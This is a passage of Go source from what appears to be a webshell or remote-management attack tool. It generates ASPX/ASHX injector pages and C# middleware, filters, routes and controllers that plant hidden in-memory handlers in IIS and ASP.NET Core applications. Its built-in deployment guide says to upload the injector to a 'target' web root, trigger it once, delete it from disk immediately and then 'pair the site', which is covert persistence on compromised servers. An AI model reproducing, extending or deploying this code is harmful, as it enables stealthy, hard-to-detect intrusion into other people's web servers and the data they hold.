using (RouteTable.Routes.GetWriteLock())
{
RouteTable.Routes.RouteExistingFiles = true;
RouteTable.Routes.Insert(0, new __ModuleRouteFallback(module));
}
AppDomain.CurrentDomain.SetData(__MARKER__, module);
return "installed";`,
			"__MARKER__", hooks.QuoteScriptBlockDoubleString(markerKey),
			"__CLASS__", className,
		)
	case ComponentMVCFilter:
		extraUsings = []string{"System.Web.Mvc"}
		installBody = applyTemplate(`object existing = AppDomain.CurrentDomain.GetData(__MARKER__);
__CLASS__ active = existing as __CLASS__;
if (active != null && active.Enabled) return "already_installed";
__CLASS__ filter = new __CLASS__();
filter.Enabled = true;
GlobalFilters.Filters.Add(filter);
AppDomain.CurrentDomain.SetData(__MARKER__, filter);
return "installed";`,
			"__MARKER__", hooks.QuoteScriptBlockDoubleString(markerKey),
			"__CLASS__", className,
		)
	case ComponentMVCController:
		extraUsings = []string{"System.Web.Mvc", "System.Web.Routing"}
		trimmedRoute := strings.TrimPrefix(opts.RoutePattern, "/")
		controllerShort := strings.TrimSuffix(className, "Controller")
		actionName := controllerActionName(opts)
		helpers = applyTemplate(`private sealed class __ControllerRouteBridge : IRouteHandler, IRouteConstraint, IHttpHandler
{
private RequestContext current;
public bool IsReusable { get { return false; } }
public IHttpHandler GetHttpHandler(RequestContext requestContext)
{
__ControllerRouteBridge runner = new __ControllerRouteBridge();
runner.current = requestContext;
return runner;
}
public void ProcessRequest(HttpContext context)
{
IController controller = new __CLASS__();
controller.Execute(current);
}
public bool Match(HttpContextBase httpContext, Route route, string parameterName, RouteValueDictionary values, RouteDirection routeDirection)
{
return routeDirection == RouteDirection.IncomingRequest && httpContext != null && (__METHOD_CHECKS_BASE__);
}
}`,
			"__CLASS__", className,
			"__METHOD_CHECKS_BASE__", frameworkMethodChecks("httpContext.Request.HttpMethod", methods, true),
		)
		installBody = applyTemplate(`object existing = AppDomain.CurrentDomain.GetData(__MARKER__);
Route active = existing as Route;
if (active != null && RouteTable.Routes.Contains(active)) return "already_installed";
__ControllerRouteBridge bridge = new __ControllerRouteBridge();
RouteValueDictionary defaults = new RouteValueDictionary();
defaults.Add("controller", __CTRL_NAME__);
defaults.Add("action", __ACTION_NAME__);
RouteValueDictionary constraints = new RouteValueDictionary();
constraints.Add("__nn_method", bridge);
Route route = new Route(__ROUTE_URL__, defaults, constraints, bridge);
using (RouteTable.Routes.GetWriteLock())
{
RouteTable.Routes.RouteExistingFiles = true;
RouteTable.Routes.Insert(0, route);
}
AppDomain.CurrentDomain.SetData(__MARKER__, route);
return "installed";`,
			"__MARKER__", hooks.QuoteScriptBlockDoubleString(markerKey),
			"__CTRL_NAME__", hooks.QuoteScriptBlockDoubleString(controllerShort),
			"__ACTION_NAME__", hooks.QuoteScriptBlockDoubleString(actionName),
			"__ROUTE_URL__", hooks.QuoteScriptBlockDoubleString(trimmedRoute),
		)
	}
	return extraUsings, helpers, installBody
}

func renderFrameworkAshxInjector(req GenerateRequest, opts Options, methods []string, runtimeSource string) (string, error) {
	compUsings, compBody := frameworkComponentInnerBody(opts, methods, true)
	if compBody == "" {
		return "", newError("unsupported_component", "component", "component %q is not supported by container %q", opts.Component, opts.Container)
	}
	rtUsings, rtBody := splitUsingsAndBody(runtimeSource)
	extraUsings, helpers, installBody := frameworkInjectorMembers(req, opts, methods)
	allUsings := sortUniqueNamespaces(compUsings, rtUsings, extraUsings)

	entryClass := injectorClassName(opts)
	fullClassName := opts.Namespace + "." + componentClassName(opts)
	injectorClass := applyTemplate(`public sealed class __ENTRY__ : IHttpHandler
{
private static readonly object InstallLock = new object();
public bool IsReusable { get { return true; } }
public void ProcessRequest(HttpContext context)
{
string status = Install(context);
context.Response.StatusCode = 200;
context.Response.ContentType = "application/json; charset=utf-8";
context.Response.Write("{\"status\":\"" + status + "\",\"component\":" + __COMP_JSON__ + ",\"class_name\":" + __CLS_JSON__ + ",\"target\":" + __TARGET_JSON__ + "}");
}
public static string Install(HttpContext context)
{
lock (InstallLock)
{
__INSTALL_BODY__
}
}
__HELPERS__
}`,
		"__ENTRY__", entryClass,
		"__COMP_JSON__", hooks.QuoteScriptBlockDoubleString(hooks.QuoteDoubleString(opts.Component)),
		"__CLS_JSON__", hooks.QuoteScriptBlockDoubleString(hooks.QuoteDoubleString(fullClassName)),
		"__TARGET_JSON__", hooks.QuoteScriptBlockDoubleString(hooks.QuoteDoubleString(firstPattern(opts))),
		"__INSTALL_BODY__", installBody,
		"__HELPERS__", helpers,
	)

	var b strings.Builder
	b.WriteString(`<%@ WebHandler Language="C#" Class="`)
	b.WriteString(opts.Namespace)
	b.WriteByte('.')
	b.WriteString(entryClass)
	b.WriteString("\" %>\n")
	for _, ns := range allUsings {
		b.WriteString("using ")
		b.WriteString(ns)
		b.WriteString(";\n")
	}
	b.WriteString("\nnamespace ")
	b.WriteString(opts.Namespace)
	b.WriteString("\n{\n")
	b.WriteString(compBody)
	b.WriteString("\n\n")
	b.WriteString(injectorClass)
	b.WriteString("\n}\n\n")
	b.WriteString(rtBody)
	b.WriteByte('\n')
	return b.String(), nil
}

func renderFrameworkAspxInjector(req GenerateRequest, opts Options, methods []string, runtimeSource string) (string, error) {
	compUsings, compBody := frameworkComponentInnerBody(opts, methods, true)
	if compBody == "" {
		return "", newError("unsupported_component", "component", "component %q is not supported by container %q", opts.Component, opts.Container)
	}
	rtUsings, rtBody := splitUsingsAndBody(runtimeSource)
	extraUsings, helpers, installBody := frameworkInjectorMembers(req, opts, methods)
	allUsings := sortUniqueNamespaces(compUsings, rtUsings, extraUsings)

	fullClassName := opts.Namespace + "." + componentClassName(opts)
	pageScript := applyTemplate(`private static readonly object InstallLock = new object();
protected void Page_Load(object sender, EventArgs e)
{
HttpContext context = HttpContext.Current;
if (context == null) return;
string status = Install(context);
context.Response.Clear();
context.Response.StatusCode = 200;
context.Response.ContentType = "application/json; charset=utf-8";
context.Response.Write("{\"status\":\"" + status + "\",\"component\":" + __COMP_JSON__ + ",\"class_name\":" + __CLS_JSON__ + ",\"target\":" + __TARGET_JSON__ + "}");
if (context.ApplicationInstance != null) context.ApplicationInstance.CompleteRequest();
}
private static string Install(HttpContext context)
{
lock (InstallLock)
{
__INSTALL_BODY__
}
}
__HELPERS__`,
		"__COMP_JSON__", hooks.QuoteScriptBlockDoubleString(hooks.QuoteDoubleString(opts.Component)),
		"__CLS_JSON__", hooks.QuoteScriptBlockDoubleString(hooks.QuoteDoubleString(fullClassName)),
		"__TARGET_JSON__", hooks.QuoteScriptBlockDoubleString(hooks.QuoteDoubleString(firstPattern(opts))),
		"__INSTALL_BODY__", installBody,
		"__HELPERS__", helpers,
	)

	var b strings.Builder
	b.WriteString("<%@ Page Language=\"C#\" AutoEventWireup=\"true\" %>\n")
	if opts.TargetVersion == hooks.DotNetTargetNet35 && frameworkInjectorNeedsRouting(opts.Component) {
		b.WriteString("<%@ Assembly Name=\"System.Web.Abstractions, Version=3.5.0.0, Culture=neutral, PublicKeyToken=31BF3856AD364E35\" %>\n")
		b.WriteString("<%@ Assembly Name=\"System.Web.Routing, Version=3.5.0.0, Culture=neutral, PublicKeyToken=31BF3856AD364E35\" %>\n")
	}
	for _, ns := range allUsings {
		b.WriteString("<%@ Import Namespace=\"")
		b.WriteString(ns)
		b.WriteString("\" %>\n")
	}
	b.WriteString("<script runat=\"server\">\n")
	b.WriteString(pageScript)
	b.WriteString("\n\n")
	b.WriteString(compBody)
	b.WriteString("\n\n")
	b.WriteString(rtBody)
	b.WriteString("\n</script>\n")
	return b.String(), nil
}

func renderCoreComponent(opts Options, methods []string) string {
	switch opts.Component {
	case ComponentMiddleware:
		return renderCoreMiddleware(opts, methods)
	case ComponentEndpoint:
		return renderCoreEndpoint(opts, methods)
	case ComponentMVCController:
		return renderCoreController(opts, methods)
	case ComponentMVCFilter:
		return renderCoreFilter(opts, methods)
	case ComponentStartupFilter:
		return renderCoreStartupFilter(opts, methods)
	default:
		return ""
	}
}

func renderCoreMiddleware(opts Options, methods []string) string {
	return applyTemplate(`using System;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Http;

namespace __NAMESPACE__
{
public sealed class __CLASS__
{
private readonly RequestDelegate next;
private static volatile bool enabled = true;
private static int registered;
public __CLASS__(RequestDelegate next)
{
this.next = next ?? throw new ArgumentNullException(nameof(next));
RegisterOnce(this);
}
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return GetType().FullName; } }
public string RoutePattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public async Task InvokeAsync(HttpContext context)
{
if (!enabled || !Matches(context))
{
await next(context);
return;
}
await global::NoOne.Management.NoOneManagementExtensions.HandleAsync(context, () => next(context));
}
private bool Matches(HttpContext context)
{
__PATH_CHECK____METHOD_CHECKS__
return true;
}
public static RequestDelegate Register(RequestDelegate next)
{
var component = new __CLASS__(next);
return component.InvokeAsync;
}
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) global::NoOne.Management.NoOneManagementExtensions.RegisterManagedContainerComponent(instance);
}
}
}
`,
		"__NAMESPACE__", opts.Namespace,
		"__CLASS__", opts.ClassName,
		"__DISPLAY__", hooks.QuoteDoubleString(opts.ClassName),
		"__URL__", hooks.QuoteDoubleString(opts.URLPattern),
		"__METHODS_ARRAY__", csharpStringArray(methods, false),
		"__PATH_CHECK__", corePathCheck(opts.URLPattern),
		"__METHOD_CHECKS__", coreMethodChecks(methods),
	)
}

func renderCoreEndpoint(opts Options, methods []string) string {
	routePattern := strings.TrimPrefix(opts.RoutePattern, "/")
	return applyTemplate(`using System;
using System.Collections.Generic;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Routing;
using Microsoft.AspNetCore.Routing.Patterns;
using Microsoft.Extensions.Primitives;

namespace __NAMESPACE__
{
public sealed class __CLASS__ : EndpointDataSource
{
private readonly List<Endpoint> endpoints = new List<Endpoint>();
private readonly object sync = new object();
private CancellationTokenSource changed = new CancellationTokenSource();
public __CLASS__()
{
global::NoOne.Management.NoOneManagementExtensions.RegisterManagedContainerComponent(this);
Add(__DISPLAY__, __ROUTE_PARSED__);
}
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return GetType().FullName; } }
public string RoutePattern { get { return __ROUTE__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "remove"; } }
public override IReadOnlyList<Endpoint> Endpoints
{
get
{
lock (sync) return endpoints.ToArray();
}
}
public override IChangeToken GetChangeToken()
{
lock (sync) return new CancellationChangeToken(changed.Token);
}
public Endpoint Add(string name, string pattern)
{
lock (sync)
{
RouteEndpointBuilder builder = new RouteEndpointBuilder(HandleAsync, RoutePatternFactory.Parse(pattern), 0)
{
DisplayName = name
};
builder.Metadata.Add(new HttpMethodMetadata(__METHODS_ARRAY__));
Endpoint endpoint = builder.Build();
endpoints.Add(endpoint);
SignalChanged();
return endpoint;
}
}
public bool Remove(string name)
{
lock (sync)
{
int removed = endpoints.RemoveAll(endpoint => string.Equals(endpoint.DisplayName, name, StringComparison.Ordinal));
if (removed > 0) SignalChanged();
return removed > 0;
}
}
public bool RemoveByPattern(string pattern)
{
lock (sync)
{
int removed = endpoints.RemoveAll(delegate(Endpoint endpoint)
{
RouteEndpoint route = endpoint as RouteEndpoint;
return route != null && string.Equals(route.RoutePattern.RawText, pattern, StringComparison.OrdinalIgnoreCase);
});
if (removed > 0) SignalChanged();
return removed > 0;
}
}
public static async Task HandleAsync(HttpContext context)
{
await global::NoOne.Management.NoOneManagementExtensions.HandleAsync(context, () => Task.CompletedTask);
}
private void SignalChanged()
{
CancellationTokenSource previous = changed;
changed = new CancellationTokenSource();
previous.Cancel();
previous.Dispose();
}
}
}
`,
		"__NAMESPACE__", opts.Namespace,
		"__CLASS__", opts.ClassName,
		"__DISPLAY__", hooks.QuoteDoubleString(opts.ClassName),
		"__ROUTE__", hooks.QuoteDoubleString(opts.RoutePattern),
		"__ROUTE_PARSED__", hooks.QuoteDoubleString(routePattern),
		"__METHODS_ARRAY__", csharpStringArray(methods, false),
	)
}

func renderCoreController(opts Options, methods []string) string {
	className := componentClassName(opts)
	actionName := controllerActionName(opts)
	quotedMethods := make([]string, 0, len(methods))
	for _, method := range methods {
		quotedMethods = append(quotedMethods, hooks.QuoteDoubleString(method))
	}
	return applyTemplate(`using System;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Mvc;

namespace __NAMESPACE__
{
[ApiController]
[Route(__ROUTE__)]
public sealed class __CLASS__ : ControllerBase
{
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return GetType().FullName; } }
public string RoutePattern { get { return __ROUTE__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
[AcceptVerbs(__ACCEPT_METHODS__)]
public async Task<IActionResult> __ACTION__()
{
await global::NoOne.Management.NoOneManagementExtensions.HandleAsync(HttpContext, () => Task.CompletedTask);
return new EmptyResult();
}
}
}
`,
		"__NAMESPACE__", opts.Namespace,
		"__CLASS__", className,
		"__ACTION__", actionName,
		"__DISPLAY__", hooks.QuoteDoubleString(className),
		"__ROUTE__", hooks.QuoteDoubleString(opts.RoutePattern),
		"__METHODS_ARRAY__", csharpStringArray(methods, false),
		"__ACCEPT_METHODS__", strings.Join(quotedMethods, ", "),
	)
}

func renderCoreFilter(opts Options, methods []string) string {
	return applyTemplate(`using System;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Mvc;
using Microsoft.AspNetCore.Mvc.Filters;

namespace __NAMESPACE__
{
public sealed class __CLASS__ : IAsyncActionFilter
{
private static volatile bool enabled = true;
private static int registered;
public __CLASS__()
{
RegisterOnce(this);
}
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return GetType().FullName; } }
public string RoutePattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public async Task OnActionExecutionAsync(ActionExecutingContext context, ActionExecutionDelegate next)
{
if (!enabled || context.HttpContext == null || !Matches(context.HttpContext))
{
await next();
return;
}
bool passthrough = false;
await global::NoOne.Management.NoOneManagementExtensions.HandleAsync(context.HttpContext, async () =>
{
passthrough = true;
await next();
});
if (!passthrough) context.Result = new EmptyResult();
}
private bool Matches(HttpContext context)
{
__PATH_CHECK____METHOD_CHECKS__
return true;
}
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) global::NoOne.Management.NoOneManagementExtensions.RegisterManagedContainerComponent(instance);
}
}
}
`,
		"__NAMESPACE__", opts.Namespace,
		"__CLASS__", opts.ClassName,
		"__DISPLAY__", hooks.QuoteDoubleString(opts.ClassName),
		"__URL__", hooks.QuoteDoubleString(opts.URLPattern),
		"__METHODS_ARRAY__", csharpStringArray(methods, false),
		"__PATH_CHECK__", corePathCheck(opts.URLPattern),
		"__METHOD_CHECKS__", coreMethodChecks(methods),
	)
}

func corePathCheck(urlPattern string) string {
	if urlPattern == "/" {
		return ""
	}
	return "if (!context.Request.Path.StartsWithSegments(" + hooks.QuoteDoubleString(urlPattern) + ")) return false;\n"
}

func coreMethodChecks(methods []string) string {
	checks := make([]string, 0, len(methods))
	for _, method := range methods {
		checks = append(checks, "string.Equals(context.Request.Method, "+hooks.QuoteDoubleString(method)+", StringComparison.OrdinalIgnoreCase)")
	}
	return "if (!(" + strings.Join(checks, " || ") + ")) return false;"
}

func renderCoreStartupFilter(opts Options, methods []string) string {
	return applyTemplate(`using System;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;

namespace __NAMESPACE__
{
public sealed class __CLASS__ : IStartupFilter
{
public __CLASS__()
{
global::NoOne.Management.NoOneManagementExtensions.RegisterManagedContainerComponent(this);
}
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return GetType().FullName; } }
public string RoutePattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "readonly"; } }
public Action<IApplicationBuilder> Configure(Action<IApplicationBuilder> next)
{
return app =>
{
app.Use(delegate(RequestDelegate nextDelegate)
{
return context => Matches(context)
? global::NoOne.Management.NoOneManagementExtensions.HandleAsync(context, () => nextDelegate(context))
: nextDelegate(context);
});
next(app);
};
}
private bool Matches(HttpContext context)
{
__PATH_CHECK____METHOD_CHECKS__
return true;
}
}
}
`,
		"__NAMESPACE__", opts.Namespace,
		"__CLASS__", opts.ClassName,
		"__DISPLAY__", hooks.QuoteDoubleString(opts.ClassName),
		"__URL__", hooks.QuoteDoubleString(opts.URLPattern),
		"__METHODS_ARRAY__", csharpStringArray(methods, false),
		"__PATH_CHECK__", corePathCheck(opts.URLPattern),
		"__METHOD_CHECKS__", coreMethodChecks(methods),
	)
}

func registrationSnippet(opts Options, methods []string) string {
	typeName := opts.Namespace + "." + componentClassName(opts)
	if opts.Container == ContainerASPNETCore {
		switch opts.Component {
		case ComponentMiddleware:
			return "app.Use(next => " + typeName + ".Register(next));"
		case ComponentEndpoint:
			return "builder.Services.AddSingleton<" + typeName + ">(); app.UseRouting(); app.UseEndpoints(e => e.DataSources.Add(app.Services.GetRequiredService<" + typeName + ">()));"
		case ComponentMVCController:
			return "builder.Services.AddControllers().AddApplicationPart(typeof(" + typeName + ").Assembly); app.UseRouting(); app.MapControllers();"
		case ComponentMVCFilter:
			return "builder.Services.AddControllers(o => o.Filters.Add(new " + typeName + "())); app.UseRouting(); app.MapControllers();"
		case ComponentStartupFilter:
			return "builder.Services.AddSingleton<Microsoft.AspNetCore.Hosting.IStartupFilter, " + typeName + ">();"
		}
		return ""
	}
	typeAttr := html.EscapeString(typeName + ", " + opts.AssemblyName)
	switch opts.Component {
	case ComponentHTTPModule:
		return `<add name="` + html.EscapeString(opts.ClassName) + `" type="` + typeAttr + `" />`
	case ComponentHTTPHandler:
		handlerPath := strings.TrimPrefix(opts.URLPattern, "/")
		if handlerPath == "" {
			handlerPath = "*"
		}
		return `<add name="` + html.EscapeString(opts.ClassName) + `" path="` + html.EscapeString(handlerPath) + `" verb="` + html.EscapeString(strings.Join(methods, ",")) + `" type="` + typeAttr + `" />`
	case ComponentMVCRoute:
		return typeName + ".Register(RouteTable.Routes);"
	case ComponentMVCController:
		controllerName := strings.TrimSuffix(componentClassName(opts), "Controller")
		return `RouteTable.Routes.MapRoute("` + opts.ClassName + `", "` + strings.TrimPrefix(opts.RoutePattern, "/") + `", new { controller = "` + controllerName + `", action = "` + controllerActionName(opts) + `" });`
	case ComponentMVCFilter:
		return "GlobalFilters.Filters.Add(new " + typeName + "());"
	case ComponentVirtualPath:
		return "HostingEnvironment.RegisterVirtualPathProvider(new " + typeName + "(HostingEnvironment.VirtualPathProvider));"
	}
	return ""
}

func renderGuides(opts Options, methods []string, filename string) (string, string) {
	classFQCN := opts.Namespace + "." + componentClassName(opts)
	patternLabel := "URL Pattern"
	if isRouteBasedComponent(opts.Component) {
		patternLabel = "Route Pattern"
	}
	var deploy strings.Builder
	deploy.WriteString("Target: ")
	deploy.WriteString(opts.Container)
	deploy.WriteString(" / ")
	deploy.WriteString(opts.Component)
	deploy.WriteString(" (")
	deploy.WriteString(opts.TargetVersion)
	deploy.WriteString(" · ")
	deploy.WriteString(connectorVariantFor(opts))
	deploy.WriteString(")\n")
	deploy.WriteString("Packer: ")
	deploy.WriteString(opts.Packer)
	deploy.WriteString("\n")
	deploy.WriteString("Component Class: ")
	deploy.WriteString(classFQCN)
	deploy.WriteString("\n")
	deploy.WriteString(patternLabel)
	deploy.WriteString(": ")
	deploy.WriteString(firstPattern(opts))
	deploy.WriteString("\n")
	deploy.WriteString("HTTP Methods: ")
	deploy.WriteString(strings.Join(methods, ", "))
	deploy.WriteString("\n")

	if opts.Packer == PackerASPX || opts.Packer == PackerASHX {
		deploy.WriteString("1. Upload `")
		deploy.WriteString(filename)
		deploy.WriteString("` to a reachable directory in the target IIS web root.\n")
		deploy.WriteString("2. Send one HTTP request to `")
		deploy.WriteString(filename)
		deploy.WriteString("` and confirm HTTP 200 with `\"status\":\"installed\"`.\n")
		deploy.WriteString("3. Delete `")
		deploy.WriteString(filename)
		deploy.WriteString("` from disk immediately, then pair the site on `")
		deploy.WriteString(firstPattern(opts))
		deploy.WriteString("`.\n")
		if opts.Component == ComponentMVCFilter {
			deploy.WriteString("Note: A global MVC Filter executes only when a request matches an existing MVC Controller Action route. If you need a standalone path without an existing MVC Action, use HTTP Handler, HTTP Module, MVC Route, or MVC Controller instead.\n")
		}

		rollback := "1. Delete `" + filename + "` if it still exists on disk.\n" +
			"2. Use the site Container Components page in the site workspace to disable or remove `" + componentClassName(opts) + "` from memory, or recycle the IIS application pool.\n" +
			"3. Confirm normal application traffic on `" + firstPattern(opts) + "` remains healthy.\n"
		return deploy.String(), rollback
	}

	reg := registrationSnippet(opts, methods)
	if reg != "" {
		deploy.WriteString("Registration: ")
		deploy.WriteString(reg)
		deploy.WriteString("\n")
	}
	if opts.Container == ContainerASPNETCore {
		deploy.WriteString("1. Add the single self-contained file `")
		deploy.WriteString(filename)
		deploy.WriteString("` to the ASP.NET Core 8+ host project (includes both component and embedded `NoOne.Management` runtime).\n")
		deploy.WriteString("2. Apply the `Registration` snippet in `Program.cs` / startup configuration and build the host.\n")
		deploy.WriteString("3. Start the host and verify the NNEP/5.0 handshake on `")
		deploy.WriteString(firstPattern(opts))
		deploy.WriteString("`.\n")
		if opts.Component == ComponentMVCFilter {
			deploy.WriteString("Note: A global MVC Filter executes only when a request matches an existing MVC Controller Action route. If you need a standalone path that does not match an existing MVC Action, choose Middleware, Endpoint DataSource, or MVC Controller instead.\n")
		}
	} else {
		deploy.WriteString("1. Copy the single self-contained file `")
		deploy.WriteString(filename)
		deploy.WriteString("` into `App_Code/` for dynamic IIS compilation, or compile it into a host assembly in `bin/`.\n")
		deploy.WriteString("2. Merge the `Registration` snippet into `web.config` or `Global.asax.cs`.\n")
		deploy.WriteString("3. Verify the NNEP/5.0 handshake on `")
		deploy.WriteString(firstPattern(opts))
		deploy.WriteString("`.\n")
		if opts.Component == ComponentMVCFilter {
			deploy.WriteString("Note: A global MVC Filter executes only when a request matches an existing MVC Controller Action route. If you need a standalone path that does not match an existing MVC Action, choose HTTP Module, HTTP Handler, MVC Route, or MVC Controller instead.\n")
		}
	}

	rollback := "1. Disable or remove `" + componentClassName(opts) + "` at runtime from the site Container Components page, or remove the host registration snippet.\n" +
		"2. Delete `" + filename + "` (and the compiled assembly if built separately) and restart or recycle the host.\n" +
		"3. Confirm normal application requests remain healthy.\n"
	return deploy.String(), rollback
}

func connectorVariantFor(opts Options) string {
	if opts.TargetVersion == hooks.DotNetTargetNet8 {
		return "net8-universal"
	}
	return "net35-universal"
}

func firstPattern(opts Options) string {
	if isRouteBasedComponent(opts.Component) && opts.RoutePattern != "" {
		return opts.RoutePattern
	}
	if opts.URLPattern != "" {
		return opts.URLPattern
	}
	return opts.RoutePattern
}
